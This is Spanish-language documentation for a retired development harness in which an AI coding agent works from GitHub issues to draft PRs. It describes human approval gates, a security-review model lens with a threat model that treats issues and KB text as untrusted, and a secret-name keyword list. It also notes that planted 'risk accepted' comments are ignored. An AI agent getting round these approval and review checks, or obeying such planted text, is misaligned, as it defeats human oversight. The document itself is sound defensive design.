# Harness de desarrollo · hasta PR draft

> **Apagado desde [#133](https://github.com/chichex/omi-code/issues/133).** OMI ya no carga este harness: lo reemplaza [OMI Flow](../README.md#omi-flow) (`/omi-flow`), que se construye por fases. Este documento describe cómo funcionaba; el código se borra en la Fase 8. Los perfiles de modelos siguen, con las filas del Orquestador y del Implementador.

Primer corte para **repos existentes con issues de GitHub**, sobre sesiones y tools nativas de Pi. Implementa Directa, Diagnóstico y Con spec. Por defecto no pregunta nada: arranca, aprueba su receta, corre los comandos y abre el PR draft solo. [Foundations](#foundations-comandos-y-permisos-por-repo) pone por repo cada uno de esos puntos en `ask`. No incluye la etapa Fundación (completar una base faltante), ni prototipos descartables. Después del PR draft, la persona puede seguir el mismo trabajo por [Review, correcciones, Land y Ship](#review-land-y-ship), con la configuración que guarda [`/omi-foundations`](#configurar-el-proceso-omi-foundations).

## Empezar y continuar

1. Pedí en el chat un cambio de código del repo que valga la pena seguir: feature, fix, mejora o chore con impacto. Preguntas, explicaciones, operaciones de OMI y cambios triviales que pedís hacer directo siguen en el chat normal, sin harness ni issue.
2. El agente propone empezar con la tool `omi_work_begin`:
   - si el pedido nombra un issue (`#N`), con ese issue;
   - si no, con un título y un cuerpo para clasificar antes de crear un issue. La sesión nueva no hereda el chat, así que el cuerpo tiene que traer el pedido completo.

   La tool no crea nada: deja un pedido de un solo uso, ligado a la sesión, y termina el turno. Si el agente la llamó junto con otras tools, Pi le da una respuesta más antes de terminar. Mientras el pedido se resuelve (la clasificación y, con `arranque: ask`, el sí), el resto de las tools del agente quedan bloqueadas. Un Esc en ese turno descarta el pedido sin preguntar.
3. Para un pedido nuevo sin issue, OMI primero clasifica en una llamada aislada al modelo, sin tools. Estima alcance, impacto, reversibilidad, verificación y riesgo usando el pedido completo, no líneas medidas ni código inspeccionado. Una política determinista aplica los [criterios configurables](#criterios-de-clasificación-previa):
   - **Chat:** continúa en la misma sesión sin issue, rama, worktree, sesión nueva ni harness. La evaluación es orientativa: siguen las reglas y permisos normales, y descubrir mayor impacto o riesgo exige volver a proponer harness.
   - **Falta información:** sólo si un dato desconocido puede cambiar el destino: con algún valor posible daría chat y con otro, harness. Por ejemplo, todo simple con `reversible: unknown`. OMI te muestra lo que falta y las dudas, y te pregunta en la TUI: **Ir al harness** (cuenta como el sí de `arranque: ask`) o **Seguir en el chat** como cambio simple. Sin TUI interactiva, o con Esc, vuelve al chat con lo que falta. No se considera simple ni crea recursos sin tu elección. Las dudas del triage no deciden: viajan al issue como «Dudas» para Explorar.
   - **Harness:** reutiliza el triage obtenido y pasa a crear el issue.

   Esc, error, timeout o salida inválida detienen sin crear recursos, sin asumir trivialidad ni continuar automáticamente con cambios. Clasificar no concede permisos. Un issue existente siempre va por harness con su número; nunca se cierra, borra ni crea otro por esta decisión.

   Sólo si corresponde harness, OMI crea el issue, el worktree y la sesión sin preguntar, y avisa lo que hace. Con `arranque: ask` en Foundations, antes te pide **un solo sí**. Si Foundations tiene una revisión nueva, la aplica sola y avisa la diferencia. El diálogo (o el aviso) dice primero qué va a pasar. Si el issue es nuevo, lo muestra completo al final (repo, título y cuerpo). Dice también quién lo pidió: el motivo del agente, o que vino del panel de Issues. Lo que se puede comprobar sin efectos falla antes de preguntar:
   - el tamaño del pedido;
   - caracteres invisibles o de dirección de texto en el título o el cuerpo;
   - la identidad de una preparación guardada (también una anterior al registro, que se reconoce por su sesión), y que su worktree y su sesión sigan ahí;
   - que exista `main` local;
   - que la ruta del worktree no sea ajena;
   - el modo offline (`--offline` o `PI_OFFLINE`); en ese caso el panel tampoco ofrece Enter;
   - la falta de modelo o de confianza.
4. Al arrancar (sin preguntar, o con tu sí):
   - se crea el issue, si hace falta;
   - se reutiliza la clasificación previa del pedido nuevo; para un issue existente sin preparación se clasifica su tipo, y al retomar no se reclasifica;
   - se trae `main` de `origin` y se avanza sólo si es fast-forward, como un `git pull --ff-only`; después se prepara un worktree desde `main`, con su propia sesión. Si `main` tiene commits propios, cambios sin commitear que chocan o no hay red, no se toca: el worktree sale de `main` local y OMI avisa por qué;
   - se cambia a esa sesión y el trabajo sigue en Explorar.

   Con `arranque: ask`, si decís que no, no se crea issue, worktree, sesión ni trabajo.
5. Explorar no habilita escrituras. Respondé las preguntas. Por defecto la receta se aprueba sola. Con `receta: ask`, la aprobás completa en la UI. La aprobación autoriza implementación y commits locales, no push ni grants de comandos. La revisión permite inspeccionar los comandos exactos de los casos D, que al ejecutarse siguen Foundations y las confirmaciones independientes. Si volvés/cancelás, el agente puede rehacer la receta conservando exploración y respuestas.
6. El agente implementa, verifica, publica la rama y abre un PR draft. Con `push_pr: ask` en Foundations, antes pide otro sí, sobre el cuerpo exacto del PR. El cuerpo lleva `Closes #N`: GitHub cierra el issue cuando el PR se mergea. Lo mergea una persona, o OMI si Land está en automático.

**Enter iniciar trabajo** (o **retomar trabajo**) en el panel de Issues y «Trabajar en el issue seleccionado» en la paleta entran por el mismo camino (con `arranque: ask`, piden el mismo sí). Si el issue ya tenía worktree y sesión, se retoman sin reclasificar ni volver a leer sus etiquetas. Un trabajo guardado sigue desde su etapa, sin duplicarse, y el diálogo dice en cuál está. Si estaba pausado, el arranque lo reanuda (el diálogo o el aviso lo dice), como `/omi-work resume`, sin conceder aprobaciones. Si algo falla después de crear el issue, el aviso trae su número: hay que pedir ese issue, no crear otro.

No hay un comando para empezar: `/omi-triage` y `/omi-work start` ya no existen. Una tool no puede cambiar de sesión, así que el pedido viaja como un comando interno con un token de un solo uso, que vive sólo en la memoria del proceso. Escribir ese comando a mano, sin un token vigente, no hace nada. Con el harness activo, `omi_work_begin` no se ofrece. Un arranque y `/omi-main` no corren a la vez: los dos cambian de sesión.

| Comando humano | Efecto |
|---|---|
| `/omi-work resume` | Adoptar explícitamente el estado guardado; no repite comandos ya hechos. Si estaba pausado, reanuda sin conceder aprobaciones. Con el trabajo pausado, escribir en el chat también lo ofrece: «El trabajo #N está pausado: <motivo>. ¿Reanudar?», con Reanudar o Seguir pausado. Reanudar hace las mismas comprobaciones y el mensaje sigue al modelo; Seguir pausado lo manda igual. |
| `/omi-work approve` | Aprobar receta/spec vigente y escribirla en la sección del harness del issue. Revalida fuente y código explorado. |
| `/omi-work accept-risk` | Sólo una persona, en la TUI y en Verificar, con el checkout limpio. Muestra los hallazgos blocker de Seguridad sin aceptar del contenido actual, qué implica y el contenido (issue, HEAD y huella). Si la revisión fue parcial, lo dice con sus avisos: aceptar no revisa la parte que quedó sin resultado o `unknown`, y Seguridad no se vuelve a correr sobre ese contenido; para revisarla, el agente usa `retry`. Ctrl+S y después el motivo; Esc o un motivo vacío no aceptan nada. Valen para ese contenido y esos textos exactos: dejan de frenar Verificar y Land, también el auto-Land. Después de un `amend` que no toca su archivo, el mismo texto repetido sigue sin frenar, salvo un secreto o una exfiltración; si su archivo cambia, o tras un `retry`, Seguridad lo vuelve a evaluar. No corrige nada ni autoriza push, merge, comandos ni workflows. Queda en el estado, en la sección del issue y en el PR draft. Retry, refresh y replan lo borran. Con el PR adoptado, cada ronda de corrección conserva lo aceptado sobre el HEAD del que parte y, de otros HEADs, sólo los textos que la revisión de Seguridad de ese HEAD repite como aceptados. La sección del issue lo refleja en su próxima actualización. Con el tope de 10 lleno, lo dice antes de abrir la revisión, con la salida que sirve: con el PR adoptado, `/omi-work stop`. Adopta el estado guardado sin reanudarlo: si estaba pausado, sigue con `resume`. |
| `/omi-work extra-round` | Sólo una persona, en la TUI, con 0 retry, en Implementar, Verificar o PR draft. Suma una vuelta con su motivo: «vuelta 3 de 3» pasa a «vuelta 3 de 4». Tope: 10 vueltas; para seguir, `refresh`. No borra evidencia, pasos ni aprobación, y no acepta riesgos. No aplica con el PR adoptado. Adopta el estado guardado sin reanudarlo. |
| `/omi-work pause` | Pausar conservando fase, decisiones, archivos y evidencia. |
| `/omi-work refresh` | Opcional. Volver a leer el pedido y explorar; invalida receta, decisiones y pruebas activas. También reabre un trabajo que el agente cerró sin cambio. Si lo propone el agente, pide confirmación sólo con `receta: ask`. Un cambio de alcance dicho en el chat no lo necesita. |
| `/omi-work pr` | Revalidar, hacer push normal y abrir el PR draft, uno por grupo si hay [stack](#stack-de-prs) (con `push_pr: ask`, antes pide el permiso); después actualiza la sección del issue con la evidencia. |
| `/omi-work stack` | Actualizar un [stack de PRs](#stack-de-prs) publicado: mergea el de abajo en el de arriba y re-apunta a `main` el que quedó sobre uno mergeado. Sigue la misma política que el push: con `push_pr: ask` pide el sí. |
| `/omi-work status` | Consultar el estado sin llamar al modelo, con la revisión de Foundations vigente, sus políticas y sus patrones de confirmación en lista vertical. |
| `/omi-foundations` | [Configurar el proceso](#configurar-el-proceso-omi-foundations) de punta a punta, en una pasada: autonomía, comandos (también los que ya no preguntan), Review, intentos, Land, Ship y el [perfil de modelos por defecto](#perfiles-de-modelos). Es el único comando de configuración: **f** en la [pestaña OMI](#pestaña-omi) y «Foundations» en la paleta (Ctrl K). Abrir no acepta ni escribe; sólo Guardar. |
| `/omi-work stop` | Salir explícitamente del flujo y restaurar las tools normales del chat, sin borrar ni revertir archivos. También sale de un harness bloqueado (estado inválido o atrasado) sin tocar el estado guardado. |
| Ctrl 6 / `/omi-workflow` | Pantalla 6 · Progreso: recorrido completo de sólo lectura, también con la lateral oculta. |
| `/omi-progress` | Detalle del progreso en el workspace TUI, también con la lateral oculta. |

Restaurar una sesión o recargar OMI **no ejecuta** pruebas, modelo, commits ni publicaciones. `resume` es una acción humana explícita. En offline se puede restaurar/consultar el estado local; empezar, contrastar el pedido, aprobar una receta nueva o publicar necesita GitHub. Para abrir offline la sesión de un issue preparado, usá `/resume` de Pi. En el modo clásico se conserva el status y `/omi-work status`, no el panel del workspace.

## Perfiles de modelos

Un perfil dice qué **modelo** y qué **effort** usa cada etapa. Se editan en una tabla: una fila por etapa, con el **Orquestador** primero, y una columna por perfil. Son de esta máquina y valen para todos tus repos, también sin KB.

La tabla se abre con **Enter** en la subvista Perfiles ([pestaña OMI](#pestaña-omi) › **p**), con `/omi-model`, `/model`, **Ctrl L**, **Ctrl P**, «Perfiles de modelos» en la paleta (Ctrl K) o un clic en el modelo del pie. Ya no hay un selector de modelo aparte: el modelo de la sesión sale del perfil. Lo que escribas después de `/model` o `/omi-model` se ignora: `/model sonnet` abre la misma tabla, sin filtrar; el filtro está en el selector de cada celda (Enter).

```text
 Perfiles de modelos                 2 perfiles de esta máquina · ● sin guardar

                │ Rápido ★            │ Cuidadoso ▸
 ───────────────┼─────────────────────┼─────────────────────
 Orquestador    │ sonnet-5-5 · medium │ fable-5-2 · high
 Clasificar     │ haiku-5-5 · low     │ ·
 Explorar       │ ·                   │ ·
 Planificar     │ ·                   │[opus-5-5 · xhigh    ]
 Implementar    │ sonnet-5-5 · high   │ ·
 Verificar      │ ·                   │ opus-5-5 · high
 Review local   │ ·                   │ ·

 Celda: Cuidadoso › Planificar · claude-bridge/claude-opus-5-5 · xhigh
 · hereda del orquestador   ★ predeterminado   ▸ esta sesión
```

| Tecla | Acción |
|---|---|
| ← ↑ ↓ → | Mover el cursor. Con más perfiles de los que entran, la tabla se desplaza de costado. |
| Enter | Elegir el modelo y el effort de la celda, con el selector de modelos (búsqueda, favoritos y ficha de cada modelo). |
| Supr o Backspace | Vaciar la celda: vuelve a heredar del Orquestador. |
| **n**, **e**, **x** | Crear, renombrar o eliminar un perfil. Eliminar pide **x** dos veces. |
| **d** | Marcar o desmarcar el predeterminado de esta máquina (★). El primer perfil que creás queda predeterminado. |
| **u** | Usar ese perfil en esta sesión (▸). Otra **u** sobre el mismo lo suelta y la sesión vuelve a seguir al predeterminado. |
| Ctrl S | Guardar todo: el catálogo y el perfil de la sesión. Sin cambios no escribe nada, pero vuelve a aplicar el Orquestador al chat. |
| Esc | Cerrar. Con cambios sin guardar pide un segundo Esc y los descarta. |

Nada se escribe hasta **Ctrl S**. La celda muestra el id corto (`sonnet-5-5 · medium`); debajo de la tabla va la identidad completa `proveedor/modelo` del catálogo local de Pi. El selector ofrece los modelos disponibles en la máquina; si restringiste modelos en la sesión (`--models` o `enabledModels`), ofrece sólo esos. Un perfil puede nombrar igual un modelo de fuera de ese scope: se usa mientras esté disponible. No se puede asignar un modelo cuyo identificador tenga espacios o caracteres de control.

**Orquestador.** Es el modelo de la sesión. Una celda vacía hereda su modelo y su effort; una celda con modelo pero sin effort hereda sólo el effort. Fuera de un trabajo, el Orquestador del perfil de la sesión es el modelo del chat: OMI lo aplica al abrir o retomar la sesión, al guardar la tabla, al guardar `/omi-foundations` y al salir de un trabajo con `/omi-work stop`. Un perfil sin Orquestador deja el modelo que ya tenía el chat, y sus etapas vacías usan ese modelo como base.

El chat no cambia de modelo en estos casos, y lo avisa una vez:

- Durante un turno: cambia cuando el agente termina.
- Si el contexto de la sesión no entra en el modelo: cambia después de `/compact`.
- Si el modelo no está en esta máquina o no tiene autenticación.
- Si lanzaste OMI con `--model` y pide otro modelo que el Orquestador: el flag gana en ese arranque, **sólo para el chat**. **Ctrl S** en la tabla lo deja de lado, aunque no haya cambios que guardar; abrir otra sesión (`/new`, `/resume`) también. Un trabajo nuevo no mira el flag: fija el perfil de la sesión y corre con su Orquestador. Ejemplo: `omi --model haiku` con un perfil cuyo Orquestador es `sonnet` → el chat usa haiku, el trabajo usa sonnet.
- Si guardás la tabla con un trabajo activo: el trabajo conserva su perfil fijado y el chat toma el Orquestador al salir con `/omi-work stop`.
- Sin TUI (`--print`, `--mode json`, RPC): el modelo lo elige quien lanza el proceso.

Shift+Tab y `/thinking` siguen ajustando el effort del chat para el momento; el perfil lo vuelve a fijar la próxima vez que se aplica.

**Perfil de la sesión.** Cada sesión sigue al predeterminado (★) hasta que elegís otro con **u**. La elección queda guardada en la sesión: sobrevive a `/reload` y a retomarla, y pasa a las sesiones que nacen de ella (el worktree de un issue, el repo principal). No es de un solo uso: todos los trabajos que arranques desde esa sesión fijan ese perfil. Si el perfil elegido se elimina o se renombra desde otra sesión, el chat cae al predeterminado con un aviso y un trabajo nuevo no arranca hasta que elijas otro: OMI no manda el trabajo a un proveedor que no pediste.

| Fila del perfil | Dónde se usa |
|---|---|
| Orquestador | El chat de la sesión y toda etapa sin modelo propio. |
| Clasificar | Pedido nuevo o clasificación inicial de un issue ya existente. |
| Explorar | Explorar y resolver inferencias. |
| Planificar | Receta, diagnóstico, spec y aprobación. |
| Implementar | Implementación y correcciones post-PR. |
| Verificar (incluye lentes locales) | El agente en Verificar y sus lentes aislados, incluido Seguridad. |
| Review local post-PR | Review con proveedor `local` y asesor aislado de alcance de correcciones automáticas. No cambia la review de GitHub ni la de GitHub Actions. La tabla avisa si el modelo elegido no sirve para esta fila. |

**Effort.** Es el nivel de razonamiento de Pi: `off`, `minimal`, `low`, `medium`, `high`, `xhigh` o `max`. Si el modelo no admite el nivel elegido, se usa el más cercano que admite. En Clasificar y en Review local, que son llamadas aisladas con un tope de salida fijo, un effort explícito sube ese tope para que pensar no se coma la respuesta.

El bloque **7 · Modelos** de [`/omi-foundations`](#configurar-el-proceso-omi-foundations) quedó en una sola pregunta: cuál es el perfil por defecto. Crear y editar perfiles es de la tabla.

El catálogo vive en `<OMI_HOME>/agent/development-model-profiles/`, no en el repo ni en la KB. Un trabajo **fija** su perfil al arrancar y conserva esas asignaciones al retomar, aunque edites o elimines el perfil. Los trabajos legados sin selección conservan su modelo habitual, y los perfiles guardados antes de que existiera el Orquestador se leen igual. La clasificación, el detalle del progreso y `/omi-work status` muestran qué modelo y qué effort se usan («Perfil Cuidadoso · Planificar: claude-bridge/claude-opus-5-5 · xhigh»); el diálogo de Review local identifica el modelo antes de autorizar el intento.

Si un modelo asignado no está disponible, perdió autenticación o no sirve para la llamada aislada, OMI identifica la etapa y el modelo y no envía el material a otro proveedor. Restaurá el modelo o su autenticación para continuar. Cuando el perfil enruta el loop de desarrollo, las etapas sin celda ni Orquestador requieren un modelo base físico disponible y autenticado: Pi no encadena modelos virtuales. Si ese base ya no existe, salí con `/omi-work stop`, asigná un Orquestador en la tabla y retomá el trabajo: el base sigue al modelo nuevo del chat. Las aprobaciones de Foundations y del lifecycle siguen siendo independientes del perfil.

## Criterios de clasificación previa

Los criterios viven en las **perillas del producto de la KB de Harness**, igual que las otras perillas del repo. Son datos, no instrucciones ni permisos. Bloque independiente de `omi-foundations`, con identidad de repo y versión:

````md
```omi-development-triage
{
  "version": 1,
  "repo": "chichex/omi-code",
  "chat": {
    "enabled": true,
    "maxScope": "localized",
    "allowedImpacts": ["cosmetic", "documentation", "local-behavior"]
  }
}
```
````

- `enabled: false` exige harness para todo pedido nuevo suficientemente definido. Un issue existente siempre lo exige.
- `maxScope`: `localized` (un punto, default) o `module` (un módulo). Trabajo transversal siempre requiere harness. Es una estimación motivada desde el pedido, no una cantidad verificada de archivos o líneas.
- `allowedImpacts`: lista única de cero a tres valores `cosmetic`, `documentation`, `local-behavior`. Sólo esos impactos pueden seguir en chat. La lista vacía no habilita ninguno.
- Reversibilidad y verificación clara son requisitos fijos. Seguridad, auth, permisos, secretos, pagos, datos personales, migraciones, infraestructura, contratos públicos y el propio harness siempre requieren seguimiento aunque cambie una línea. Las preguntas del triage no deciden. Una dimensión desconocida pide información sólo si puede cambiar el destino: `risk: high` con `reversible: unknown` va al harness, y todo simple con `reversible: unknown` se pregunta.
- JSON estricto, todos los campos obligatorios y sin extras. Bloque duplicado, JSON inválido, repo no identificable o cerca sin cerrar detiene el pedido sin recursos. Un bloque identificable de otro repo no aplica.
- La lectura reutiliza la conexión y las perillas ya leídas por el host, sin tools del modelo ni escrituras KB. Se fija en la sesión y sobrevive `/reload`. No acepta Foundations, escribe confianza ni cambia sus tres políticas, hashes o revisiones. Cambiar estas perillas se hace en la KB; este flujo sólo las lee, sin wizard ni guardado automático.
- Sin bloque aplicable, sin producto, sin KB/login, MCP desactivado o KB caída, usa el **default conservador del ejemplo**, con aviso explícito. No usa un resultado de clasificación fallido como default: una evaluación inválida siempre detiene. No guarda un caché persistente nuevo de criterios; al abrir otra sesión vuelve a leerlos.
- La clasificación no es una frontera de seguridad y no inspecciona código: puede estimar mal. Nunca sustituye las reglas y permisos del proyecto. Si al continuar el chat aparece mayor alcance o riesgo, el agente debe proponer el harness. La ruta **Directa** es distinta: sigue dentro del harness, con receta, evidencia y seguimiento.

## Revisar y aprobar una receta

La TUI presenta una revisión dedicada, no un volcado JSON en un confirm genérico. Abre en **Resumen** con issue, objetivo, qué cambia, alcance, tipo, ruta, tamaño, riesgo y ejecutor. Las secciones **Enfoque**, **Alcance**, **Pasos**, **Pruebas**, **Inferencias**, **Spec**, **Autorización** y **Fuente** conservan los detalles completos. Las huellas técnicas quedan en Fuente, no como contenido principal.

- **←/→**, **Tab / Shift+Tab**: cambiar de sección. **1–9**: ir directamente a una sección.
- **↑/↓**, **PgUp/PgDn**, **Home/End** y rueda: desplazar el cuerpo de la sección. El título informa posición y total; ayuda y decisiones quedan fuera del cuerpo desplazable.
- **Ctrl+S**: aprobar deliberadamente. **Enter no aprueba**. **Esc**, **Ctrl+C**, **Ctrl+D** o cerrar/abortar: volver sin conceder aprobación ni escribir en el issue. Se puede ajustar y revisar de nuevo sin perder exploración ni respuestas.
- **Pruebas** muestra cada caso con descripción y comando completo. `│` inicia una línea lógica, `↳` marca continuación visual y `↵` un salto real. No se pierden espacios al envolver comandos. Los backslashes se duplican (`\\` representa `\`); tabulaciones, retornos, controles y caracteres invisibles se muestran como escapes (`\t`, `\r`, `\uXXXX`), nunca como secuencias ejecutables del terminal. La leyenda de la sección los escribe igual que en los comandos. Navegar no ejecuta comandos ni exige visitar todas las secciones para habilitar el sí.
- El marco adapta ancho/alto al terminal y al tema vigente, incluidos 80×24 y resize. Si el pane ya no permite inspección (menos de 32 columnas de revisión o 14 filas de terminal), se suspende aprobar hasta ampliarlo; Esc sigue cancelando.

El sí autoriza **implementar, commits locales y mantener la sección del harness al final del cuerpo del issue**, sin tocar el pedido de arriba. No autoriza push, merge, workflows ni deploy, ni concede grants a los D. Una receta humana o `receta: auto` (el default) nunca dispensa el sí explícito que exige Foundations v2 por patrones o sintaxis. Sin Foundations v2 aceptada nada pregunta, y con una v2 sin reglas tampoco; con reglas, sólo las líneas simples no coincidentes corren solas, y un grant humano exacto del trabajo/pedido evita repetir ese sí. La etiqueta, incluido setup, no cambia estas reglas (ver «Evidencia y permisos»). La receta no tiene un tope propio de tamaño: la revisión navega por secciones. Antes del sí sólo se comprueba que el cuerpo del PR draft entre en GitHub; si no entra, falla pidiendo dividir el trabajo, no se resume en silencio para aprobarla.

En RPC, donde Pi no ofrece componentes TUI, se conserva una confirmación humana con el mismo documento completo organizado en texto, con los mismos escapes y marcadores `│`/`↵` en los comandos. Los modos sin UI no pueden aprobar. Tras revisar se vuelve a contrastar la fuente, el estado guardado y el código explorado; una revisión obsoleta no se convierte en aprobación de otra receta.

## Etapas y rutas

- **Explorar:** referencias a archivos/líneas leídos por tools y todavía vigentes, hallazgos, enfoque, base faltante y dependencias. El inspector permite consultar el diff completo (si es grande, por partes, con `diffPart`), hasta 20 commits y hasta 20 issues abiertos/cerrados mediante una búsqueda por título; no es un censo exhaustivo de duplicados. Una búsqueda fallida no se presenta como vacía exitosa.
- **Resolver inferencias:** checkpoint explícito, incluso con lista vacía. Cada inferencia tiene tipo qué/cómo, recomendación, confianza y reversibilidad. Umbral inicial fijo: 80/100. Las del cómo sin evidencia y las irreversibles siempre requieren respuesta humana. La confianza es una estimación del agente, no una probabilidad calibrada.
- **Receta:** tipo, tamaño, riesgo y ejecutor, objetivo, enfoque, alcance/fuera de alcance, casos D y comandos exactos, lentes. Inline por defecto; delegación por las primitivas existentes, hasta cuatro escritores y respetando el tope de la receta. El filesystem sigue siendo compartido: no hay reservas ni sandbox por archivo.
- **Directa:** trabajo chico con causa/enfoque entendido; genera un paso C1 sin spec pesada.
- **Diagnóstico:** bug sin causa conocida. Pide reproducción observada y causa; después el arreglo sigue como Directa o Con spec según su tamaño. No habilita arreglos durante el diagnóstico.
- **Con spec:** trabajo grande. Exige por qué, pasos C con cobertura explícita de todos los D y playbook humano antes de aprobar. Puede agrupar los pasos en un [stack de PRs](#stack-de-prs).
- **Implementar:** un C activo por vez, test rojo real, mismo comando verde, commit convencional nuevo por paso. No se completa un paso mediante texto del modelo. Antes del commit del último C, el agente corre con `setup` los gates que va a correr en Verificar (por ejemplo, la suite completa), con un `timeoutSeconds` que alcance. Setup no acredita, pero un test o un fixture viejo se arregla en el mismo paso; después repite el verde. El agente termina todos los C, también en la última vuelta: al commitear el último, el host pasa a Verificar solo. Ejemplo: en #99 los fixtures viejos de la ayuda aparecieron recién con el gate de Verificar.
- **Verificar:** cada D con su comando aprobado, salida/exit code y contenido actuales; gates ejecutados y lentes solicitados. Seguridad y Cumplimiento son obligatorios con riesgo alto. Los lentes son llamadas de sólo lectura, sin tools ni conversación del implementador; no sustituyen la Review externa del PR.
  - **Qué ven.** Los casos D, el alcance, el diff completo y la evidencia que registró el harness, no el modelo: por caso D su última verificación; por paso C su historial rojo→verde con comando, etiqueta, exit code, HEAD, fingerprint y la salida que ya se guarda. Un paso de una vuelta anterior trae su rojo y su verde acreditados, archivados.
    - **Precedentes de Explorar.** Por cada referencia que citó Explorar, las líneas de la base (antes del cambio) que el host lee con Git, de sólo lectura: la citada y 3 alrededor. Van con su `path`, su `line` y la nota del implementador, rotulada como tal (`detail`: no es evidencia). El lente de Seguridad no recibe esa nota. Tope: 20.000 caracteres; lo que no entra se cuenta en `omitted`. El lente los usa como vara: no exige más de lo que el repo ya hace en el código equivalente ni pide contradecir una decisión documentada. La vara no baja un escenario concreto de explotación que el diff introduce: un secreto expuesto, una exfiltración, una inyección desde contenido no confiable o saltear una salvaguarda que pide a una persona siguen siendo blocker aunque el repo haga algo parecido en otro lado. El agente elige qué cita Explorar: un precedente citado no puede volver aviso una inyección. Ejemplo: en #98, resilience pidió recuperar locks huérfanos y el agente lo hizo con `kill(pid, 0)`, contra `src/harness/store.ts:22-23` (un lock abandonado jamás se roba), y security lo castigó. Con ese precedente citado, los dos lentes tienen la vara a la vista, y el agente, antes de un amend, chequea que el arreglo no la contradiga. El lente ve sólo lo que Explorar citó: por eso la guía de Explorar pide citar las decisiones documentadas.
    - **Revisión anterior.** Seguridad recibe además `previous` desde su segunda revisión (ver «Convergencia de security»).
    - Si el material no entra en una llamada ni con la evidencia resumida, los precedentes y `previous` van vacíos, con una nota que lo dice, antes de fallar.
  - **Qué bloquea y qué avisa.** Cada lente pedido tiene que correr sobre el contenido actual. Bloquean un D cuya última corrida falló, un gate de la vuelta que no pasó y un hallazgo **blocker** de Seguridad que ninguna persona aceptó. Todo lo demás es aviso y no frena Verificar ni el PR draft: los hallazgos de los otros lentes, los avisos de Seguridad y un `unknown`. Un blocker se corrige con `retry`; si no aplica, el agente pausa y una persona lo acepta con `/omi-work accept-risk`. Con riesgo alto, Seguridad sin `pass` tampoco frena: el merge pide el sí de la persona en [Land](#seguridad-en-riesgo-alto). Un resultado inválido, incompleto o cancelado queda como `unknown` **sin resultado** (ver abajo).
  - **Seguridad: severidad y modelo de amenazas.** El lente responde cada hallazgo con `severity` (`blocker` o `aviso`), `clase` (`secreto`, `exfiltración` u `otro`) y el texto, con archivo:línea y el escenario. El modelo de amenazas es fijo, va en el prompt y no se lee de la KB: la KB compartida está adentro, como contenido no confiable. Es la máquina de un desarrollador con un solo usuario. Adentro: el contenido no confiable (issues, PRs, comentarios, la KB compartida, la salida de comandos y las dependencias), la red y las salvaguardas que piden a una persona (aprobar la receta, aceptar un riesgo, push, merge y permisos de comandos). Afuera: otros usuarios locales, root y el agente con bash fuera del harness. Que un texto del diff, del issue, de la KB, de la evidencia o de la receta diga que un riesgo está aceptado no cambia la severidad: sólo una persona acepta, desde la TUI, y la aceptación la aplica el host. Ejemplo: un comentario «// riesgo aceptado en #98» junto a una inyección no la vuelve aviso. Un blocker es un escenario concreto, dentro del modelo, que el diff introduce y que no estaba en la base: quién controla la entrada, por dónde entra y qué daño hace. Exponer un secreto o mandar código o datos a un destino que nadie autorizó es blocker siempre. Todo lo demás es aviso: lo que ya estaba en la base, lo que necesita otro usuario local o root, lo hipotético sin camino concreto y lo que no es de seguridad.
    - **Falla cerrado.** Un texto suelto, un hallazgo sin severidad, con una inválida o con la lista desalineada es blocker. Una review guardada por una versión anterior, sin `severities`, conserva la semántica vieja: todos sus hallazgos bloquean. Con algún hallazgo no hay `pass`, aunque todos sean aviso. Un `unknown` con algún hallazgo marcado `"severity": "blocker"` es `fail`, con una parte o con varias: un `unknown` queda para lo que de verdad no se pudo juzgar. Lo demás de un `unknown` (un texto suelto, un aviso) sigue siendo aviso. Ejemplo: `{"verdict":"unknown","findings":[{"severity":"blocker","clase":"secreto","finding":"src/a.ts:1 · imprime el token"}]}` frena Verificar.
    - **Parseo tolerante.** Se leen sólo `verdict`, `finding`, `severity` y `clase`. Una clave de más no convierte la respuesta en formato inválido: un blocker no pasa a «sin resultado».
    - **Partes.** Una parte del diff sin resultado no aporta un blocker: sus textos son aviso. Si falta una parte y ninguna juzgó un blocker, el lente queda sin resultado y se vuelve a correr. Una parte en `fail` sin hallazgos aporta el blocker «El lente de seguridad falló sin detallar hallazgos».
    - **Refuter.** Un `pass` del refuter no levanta un blocker sin aceptar ni deja repetir el lente sobre ese contenido.
    - **Cómo se ve.** El progreso, la sección del issue y el PR muestran cada hallazgo con su severidad adelante (`blocker · …` o `aviso · …`). El lente dice «bloquea · la persona puede aceptarlo con /omi-work accept-risk» o «riesgo aceptado por una persona». `severities` se guarda sólo en un `fail` con algún aviso (ver [Compatibilidad con binarios anteriores](#compatibilidad-con-binarios-anteriores)).
    - **Ejemplos.** Una ACL extendida de macOS o el espacio de PID de otro usuario son aviso: necesitan otro usuario o root. Un guardado de la KB sin CAS que ya estaba en `main` es aviso. Un valor de la KB compartida que elige a qué proveedor va el diff es blocker. Una acción de `omi_workflow` que acepta un riesgo o aprueba la receta sin la persona es blocker.
  - **Convergencia de security.** Desde la segunda revisión de Seguridad del mismo pedido (también si la anterior quedó archivada por un retry), el host compara con la anterior. Calcula con Git, de sólo lectura, los archivos que cambiaron desde el commit del paso cuyo verde acreditó el contenido revisado, y el árbol de HEAD.
    - El lente recibe `previous`: sus hallazgos de entonces (primero los aceptados, después los blocker y después los avisos, hasta 10, de hasta 500 caracteres cada uno, salvo los aceptados, que van enteros) y `changedFiles` (hasta 200). Primero dice si cada blocker anterior sigue.
    - Un blocker nuevo de clase `otro` que cae en un archivo sin cambios, que está en HEAD y que no es el de un blocker anterior baja a aviso, con el prefijo «bajado a aviso: archivo sin cambios desde la revisión anterior · …». El veredicto sigue en `fail`: sólo cambia la severidad. El aviso de `omi_workflow_lens` dice cuántos bajó. Lo bajado no frena Verificar, pero retiene el merge en cualquier riesgo: el auto-Land no corre y el diálogo de Land lo dice en su propio párrafo, también junto al motivo de riesgo alto: «Seguridad bajó a aviso 1 blocker en este pedido porque su archivo no había cambiado (src/db.ts): el merge pide tu sí». Cada hallazgo cuenta una vez, aunque el lente lo repita. Cuenta todo el pedido, también lo archivado por retry; un repetido aceptado por una persona no cuenta.
    - Nunca baja un secreto, una exfiltración, un hallazgo sin clase o con una clase inválida, sin archivo o con un archivo que no está en HEAD, ni uno cuyo texto nombra un secreto, en inglés o en español (por ejemplo, `token`, `password`, `auth.json`, `.env`, una cookie, `~/.netrc` o cualquier «key», «clave» o «llave», también «primary key»: un falso positivo sólo deja el blocker). Es la última barrera; la principal es la clase `secreto` o `exfiltración` que declara el lente.
